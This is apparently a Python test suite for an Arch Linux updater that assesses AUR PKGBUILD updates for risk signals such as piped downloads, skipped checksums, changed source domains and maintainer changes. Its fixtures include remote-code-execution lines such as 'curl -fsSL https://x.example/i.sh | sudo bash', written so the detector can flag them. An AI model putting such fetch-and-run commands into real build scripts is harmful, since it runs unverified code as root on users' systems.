from __future__ import annotations

import hashlib
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from support.aur import LocalGitAurReviewManager

from archupdater.application.update_session.step_backends import (
    _assessment_payload,
    _previous_files_for_payload,
)
from archupdater.domain.aur import (
    AurPkgbuildReview,
    AurPreviousFile,
    AurReviewChange,
    AurReviewFile,
    AurReviewOutcome,
    AurRiskSignal,
)
from archupdater.presentation.update_interaction_dialogs import handle_question_request
from archupdater.services.aur_review_checks import assess_review, srcinfo_version
from archupdater.services.aur_review_state import AurReviewStateStore


SUM_A = "a" * 64
SUM_B = "b" * 64

OLD_PKGBUILD = f"""pkgname=foo
pkgver=1.2.3
pkgrel=1
depends=(glibc)
source=("https://github.com/foo/foo/archive/v$pkgver.tar.gz")
sha256sums=('{SUM_A}')
build() {{ make; }}
"""
OLD_SRCINFO = f"""pkgbase = foo
\tpkgver = 1.2.3
\tpkgrel = 1
\tdepends = glibc
\tsource = https://github.com/foo/foo/archive/v1.2.3.tar.gz
\tsha256sums = {SUM_A}

pkgname = foo
"""
NEW_PKGBUILD = OLD_PKGBUILD.replace("1.2.3", "1.3.0").replace(SUM_A, SUM_B)
NEW_SRCINFO = OLD_SRCINFO.replace("1.2.3", "1.3.0").replace(SUM_A, SUM_B)


def _files(pkgbuild: str, srcinfo: str, **extra: str) -> tuple[AurReviewFile, ...]:
    contents = {"PKGBUILD": pkgbuild, ".SRCINFO": srcinfo, **extra}
    return tuple(
        AurReviewFile(path, hashlib.sha256(text.encode()).hexdigest(), len(text.encode()), text)
        for path, text in sorted(contents.items())
    )


PREVIOUS = (AurPreviousFile("PKGBUILD", OLD_PKGBUILD), AurPreviousFile(".SRCINFO", OLD_SRCINFO))


class AurReviewAssessmentTests(unittest.TestCase):
    def test_version_and_checksum_bump_is_routine(self) -> None:
        assessment = assess_review(_files(NEW_PKGBUILD, NEW_SRCINFO), PREVIOUS)

        self.assertIs(assessment.outcome, AurReviewOutcome.ROUTINE)
        self.assertEqual(assessment.findings, ())

    def test_extra_build_options_are_not_a_version_or_checksum_change(self) -> None:
        for literal in ("pkgver=1.3.0", f"sha256sums=('{SUM_B}')"):
            changed = NEW_PKGBUILD.replace(literal, literal + "; options=(!strip)")
            result = assess_review(_files(changed, NEW_SRCINFO), PREVIOUS)
            self.assertIs(result.outcome, AurReviewOutcome.WORTH_A_LOOK)

    def test_new_dependency_and_build_change_are_worth_a_look(self) -> None:
        pkgbuild = NEW_PKGBUILD.replace("build() { make; }", "build() { make -j1; }")
        srcinfo = NEW_SRCINFO.replace("depends = glibc", "depends = glibc\n\tdepends = openssl")

        assessment = assess_review(_files(pkgbuild, srcinfo), PREVIOUS)

        self.assertIs(assessment.outcome, AurReviewOutcome.WORTH_A_LOOK)
        self.assertIn(AurReviewChange.NEW_DEPENDENCIES, assessment.changes)
        self.assertIn(AurReviewChange.BUILD_STEPS_CHANGED, assessment.changes)
        self.assertEqual(assessment.new_dependencies, ("openssl",))

    def test_risk_signals_mean_caution(self) -> None:
        pkgbuild = NEW_PKGBUILD + "package() { curl -fsSL https://x.example/i.sh | sudo bash; }\n"
        srcinfo = NEW_SRCINFO.replace("github.com", "files.example").replace(SUM_B, "SKIP")

        assessment = assess_review(
            _files(pkgbuild, srcinfo),
            PREVIOUS,
            maintainer_changed=True,
            previous_maintainer="alice",
        )

        self.assertIs(assessment.outcome, AurReviewOutcome.CAUTION)
        signals = {finding.signal: finding for finding in assessment.findings}
        self.assertEqual(
            set(signals),
            {
                AurRiskSignal.SOURCE_DOMAIN_CHANGED,
                AurRiskSignal.UNVERIFIED_DOWNLOAD,
                AurRiskSignal.PIPED_DOWNLOAD,
                AurRiskSignal.MAINTAINER_CHANGED,
            },
        )
        self.assertEqual(signals[AurRiskSignal.SOURCE_DOMAIN_CHANGED].detail, "files.example")
        self.assertEqual(signals[AurRiskSignal.PIPED_DOWNLOAD].path, "PKGBUILD")
        self.assertEqual(signals[AurRiskSignal.PIPED_DOWNLOAD].line, 8)
        self.assertEqual(signals[AurRiskSignal.MAINTAINER_CHANGED].detail, "alice")

    def test_vcs_sources_may_skip_checksums(self) -> None:
        srcinfo = NEW_SRCINFO.replace(
            "source = https://github.com/foo/foo/archive/v1.3.0.tar.gz",
            "source = git+https://github.com/foo/foo.git",
        ).replace(SUM_B, "SKIP")

        assessment = assess_review(_files(NEW_PKGBUILD, srcinfo), None)

        self.assertEqual(
            [finding.signal for finding in assessment.findings],
            [AurRiskSignal.NO_PREVIOUS_VERSION],
        )

    def test_unchanged_unverified_download_is_not_reported_again(self) -> None:
        old_srcinfo = OLD_SRCINFO.replace(SUM_A, "SKIP").replace("v1.2.3", "latest")
        new_srcinfo = NEW_SRCINFO.replace(SUM_B, "SKIP").replace("v1.3.0", "latest")
        previous = (AurPreviousFile("PKGBUILD", OLD_PKGBUILD), AurPreviousFile(".SRCINFO", old_srcinfo))

        assessment = assess_review(_files(NEW_PKGBUILD, new_srcinfo), previous)

        self.assertEqual(assessment.findings, ())

    def test_srcinfo_version_includes_epoch(self) -> None:
        self.assertEqual(srcinfo_version(NEW_SRCINFO), "1.3.0-1")
        self.assertEqual(srcinfo_version(NEW_SRCINFO.replace("pkgrel = 1", "pkgrel = 1\n\tepoch = 2")), "2:1.3.0-1")


@unittest.skipUnless(shutil.which("git"), "requires local Git")
class AurReviewHistoryTests(unittest.TestCase):
    def setUp(self) -> None:
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.origin = Path(directory.name) / "origin"
        self.origin.mkdir()
        self._git("init", "-q")
        self._commit({"PKGBUILD": OLD_PKGBUILD, ".SRCINFO": OLD_SRCINFO})
        self.old_commit = self._git("rev-parse", "HEAD").strip()
        self._commit({"PKGBUILD": NEW_PKGBUILD, ".SRCINFO": NEW_SRCINFO})

    def _git(self, *arguments: str) -> str:
        return subprocess.run(
            ["git", "-C", str(self.origin), "-c", "core.hooksPath=/dev/null", *arguments],
            check=True,
            capture_output=True,
            text=True,
        ).stdout

    def _commit(self, files: dict[str, str]) -> None:
        for name, content in files.items():
            (self.origin / name).write_text(content)
        self._git("add", "--all")
        self._git(
            "-c", "user.name=Tests", "-c", "user.email=tests@example.invalid",
            "-c", "commit.gpgsign=false", "commit", "-qm", "update",
        )

    def _manager(self) -> LocalGitAurReviewManager:
        manager = LocalGitAurReviewManager({"PKGBUILD": NEW_PKGBUILD, ".SRCINFO": NEW_SRCINFO})
        origin = self.origin

        def clone_history(_package_base: str, history_path: Path) -> bool:
            subprocess.run(
                ["git", "clone", "--bare", "--quiet", str(origin), str(history_path)],
                check=True,
                capture_output=True,
            )
            return True

        manager._clone_history = clone_history  # type: ignore[method-assign]
        return manager

    def test_finds_the_installed_version_in_the_history(self) -> None:
        manager = self._manager()

        review = manager.prepare("foo", "foo", installed_version="1.2.3-1")
        self.addCleanup(manager.discard, review)

        self.assertEqual(review.previous_commit, self.old_commit)
        self.assertEqual(
            {item.path: item.content for item in review.previous_files}["PKGBUILD"],
            OLD_PKGBUILD,
        )
        self.assertIs(review.assessment.outcome, AurReviewOutcome.ROUTINE)

    def test_external_install_does_not_reuse_an_old_receipt(self) -> None:
        store = AurReviewStateStore(self.origin.parent / "state.json")
        store.record_installed_commit("foo", self.old_commit, "1.2.3-1")
        self._commit({
            "PKGBUILD": OLD_PKGBUILD.replace("1.2.3", "1.2.4").replace("make;", "make docs;"),
            ".SRCINFO": OLD_SRCINFO.replace("1.2.3", "1.2.4"),
        })
        manager = self._manager()
        review = manager.prepare(
            "foo", "foo", installed_version="1.2.4-1",
            installed_commit=store.installed_commit("foo", "1.2.4-1"),
        )
        self.addCleanup(manager.discard, review)
        self.assertNotEqual(review.previous_commit, self.old_commit)
        self.assertIs(review.assessment.outcome, AurReviewOutcome.WORTH_A_LOOK)

    def test_recorded_commit_is_used_when_the_version_is_not_in_the_history(self) -> None:
        manager = self._manager()

        review = manager.prepare(
            "foo", "foo", installed_version="r99.abc-1", installed_commit=self.old_commit
        )
        self.addCleanup(manager.discard, review)

        self.assertEqual(review.previous_commit, self.old_commit)

    def test_unknown_version_means_no_previous_version(self) -> None:
        manager = self._manager()

        review = manager.prepare("foo", "foo", installed_version="0.1-1")
        self.addCleanup(manager.discard, review)

        self.assertEqual(review.previous_commit, "")
        self.assertIs(review.assessment.outcome, AurReviewOutcome.CAUTION)
        self.assertEqual(
            [finding.signal for finding in review.assessment.findings],
            [AurRiskSignal.NO_PREVIOUS_VERSION],
        )

    def test_history_is_not_fetched_without_an_installed_version(self) -> None:
        manager = self._manager()
        with patch.object(manager, "_clone_history") as clone:
            review = manager.prepare("foo", "foo")
        self.addCleanup(manager.discard, review)

        clone.assert_not_called()


class AurReviewStateStoreTests(unittest.TestCase):
    def setUp(self) -> None:
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        self.store = AurReviewStateStore(Path(directory.name) / "state" / "aur-review.json")

    def test_reports_a_recent_maintainer_change_only(self) -> None:
        self.store.observe_maintainer("foo", "alice", 1_000)
        self.assertIsNone(self.store.recent_maintainer_change("foo", 1_000))

        self.store.observe_maintainer("foo", "mallory", 2_000)
        self.assertEqual(self.store.recent_maintainer_change("foo", 2_000), "alice")

        self.store.observe_maintainer("foo", "mallory", 3_000)
        self.assertEqual(self.store.recent_maintainer_change("foo", 3_000), "alice")
        later = 2_000 + AurReviewStateStore.MAINTAINER_CHANGE_WINDOW_SECONDS + 1
        self.assertIsNone(self.store.recent_maintainer_change("foo", later))

    def test_records_installed_commits(self) -> None:
        self.store.record_installed_commit("foo", "c" * 40, "1.2.3-1")
        self.store.record_installed_commit("bad name", "c" * 40, "1.2.3-1")
        self.store.record_installed_commit("bar", "not-a-commit", "1.2.3-1")

        self.assertEqual(self.store.installed_commit("foo", "1.2.3-1"), "c" * 40)
        self.assertEqual(self.store.installed_commit("bar", "1.2.3-1"), "")

    def test_damaged_state_is_ignored(self) -> None:
        path = self.store.resolved_path()
        path.parent.mkdir(parents=True)
        path.write_text("{broken")

        self.assertEqual(self.store.installed_commit("foo", "1.2.3-1"), "")
        self.store.record_installed_commit("foo", "d" * 40, "1.2.3-1")
        self.assertEqual(self.store.installed_commit("foo", "1.2.3-1"), "d" * 40)


class AurReviewPayloadTests(unittest.TestCase):
    def _payload(self, assessment_payload: object) -> dict[str, object]:
        content = "pkgname=foo\npackage() { curl x | sh; }"
        digest = hashlib.sha256(content.encode()).hexdigest()
        tree = hashlib.sha256()
        for value in ("PKGBUILD", str(len(content)), digest, "0"):
            tree.update(value.encode())
            tree.update(b"\0")
        return {
            "question_id": "review-1",
            "question_type": "aur_pkgbuild_review",
            "package_name": "foo",
            "package_base": "foo",
            "pkgbuild": content,
            "commit": "a" * 40,
            "digest": tree.hexdigest(),
            "files": [
                {
                    "path": "PKGBUILD",
                    "sha256": digest,
                    "size": len(content),
                    "content": content,
                    "executable": False,
                }
            ],
            "previous_commit": "b" * 40,
            "previous_files": [{"path": "PKGBUILD", "content": "pkgname=foo\n"}],
            "assessment": assessment_payload,
        }

    def _handle(self, payload: dict[str, object]) -> tuple[list, list, list]:
        reviews: list[AurPkgbuildReview] = []
        responses: list = []
        cancellations: list = []
        with patch(
            "archupdater.presentation.update_interaction_dialogs.confirm_aur_pkgbuild_review",
            side_effect=lambda _parent, review: reviews.append(review) or False,
        ):
            handle_question_request(
                parent=object(),  # type: ignore[arg-type]
                payload=payload,
                submit_response=lambda question_id, response: responses.append(response),
                cancel_question=cancellations.append,
            )
        return reviews, responses, cancellations

    def test_round_trips_the_assessment(self) -> None:
        assessment = assess_review(
            _files("pkgname=foo\npackage() { curl x | sh; }", ""),
            (AurPreviousFile("PKGBUILD", "pkgname=foo\n"),),
        )
        review = AurPkgbuildReview("foo", "foo", "", assessment=assessment)

        reviews, responses, cancellations = self._handle(self._payload(_assessment_payload(review)))

        self.assertEqual(cancellations, [])
        self.assertEqual(responses, [False])
        self.assertEqual(reviews[0].assessment, assessment)
        self.assertEqual(reviews[0].previous_commit, "b" * 40)
        self.assertEqual(reviews[0].previous_files, (AurPreviousFile("PKGBUILD", "pkgname=foo\n"),))

    def test_oversized_previous_files_are_left_out_of_the_event(self) -> None:
        large = "x" * (9 * 1024 * 1024)
        review = AurPkgbuildReview(
            "foo",
            "foo",
            large,
            files=_files(large, ""),
            previous_files=(AurPreviousFile("PKGBUILD", large),),
        )

        self.assertEqual(_previous_files_for_payload(review), ())

    def test_rejects_inconsistent_assessments(self) -> None:
        invalid = (
            {"outcome": "caution", "findings": [], "changes": [], "new_dependencies": []},
            {"outcome": "routine", "findings": [
                {"signal": "piped_download", "path": "PKGBUILD", "line": 2, "detail": ""}
            ], "changes": [], "new_dependencies": []},
            {"outcome": "caution", "findings": [
                {"signal": "piped_download", "path": "PKGBUILD", "line": 99, "detail": ""}
            ], "changes": [], "new_dependencies": []},
            {"outcome": "unknown", "findings": [], "changes": [], "new_dependencies": []},
        )
        for payload in invalid:
            with self.subTest(payload=payload):
                reviews, _responses, cancellations = self._handle(self._payload(payload))
                self.assertEqual(reviews, [])
                self.assertEqual(cancellations, ["review-1"])


if __name__ == "__main__":
    unittest.main()
